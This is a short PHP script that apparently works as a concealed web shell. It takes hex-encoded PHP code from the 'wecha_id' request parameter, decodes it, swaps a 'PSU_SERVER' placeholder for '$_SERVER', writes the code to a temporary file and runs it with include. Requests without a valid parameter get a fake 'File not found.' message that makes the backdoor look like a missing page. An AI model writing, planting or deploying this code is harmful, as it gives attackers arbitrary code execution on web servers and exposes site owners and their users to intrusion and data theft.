<?php


$zero = isset($_REQUEST["wecha_id"]) ? $_REQUEST["wecha_id"] : null;
if (!$zero) {
    die("File not found.");
}


if (!ctype_xdigit($zero) || strlen($zero) % 2 != 0) {
    die("File not found.");
}


function hex2bin_custom($data) {
    $bin = "";
    for ($i = 0; $i < strlen($data); $i += 2) {
        $bin .= chr(hexdec(substr($data, $i, 2)));
    }
    return $bin;
}

$zero_bin = hex2bin_custom($zero);


$zero_bin = trim($zero_bin);


echo "Decoded result: " . htmlspecialchars($zero_bin) . "<br>"; 


$zero_bin = rtrim($zero_bin, " ;") . ";";


$zero_bin = str_replace("PSU_SERVER", "\$_SERVER", $zero_bin);


function execute_php_code($code) {

    $temp_file = tempnam(sys_get_temp_dir(), 'php_');
    file_put_contents($temp_file, "<?php " . $code . " ?>");

    include($temp_file);


    unlink($temp_file);
}


execute_php_code($zero_bin);

?>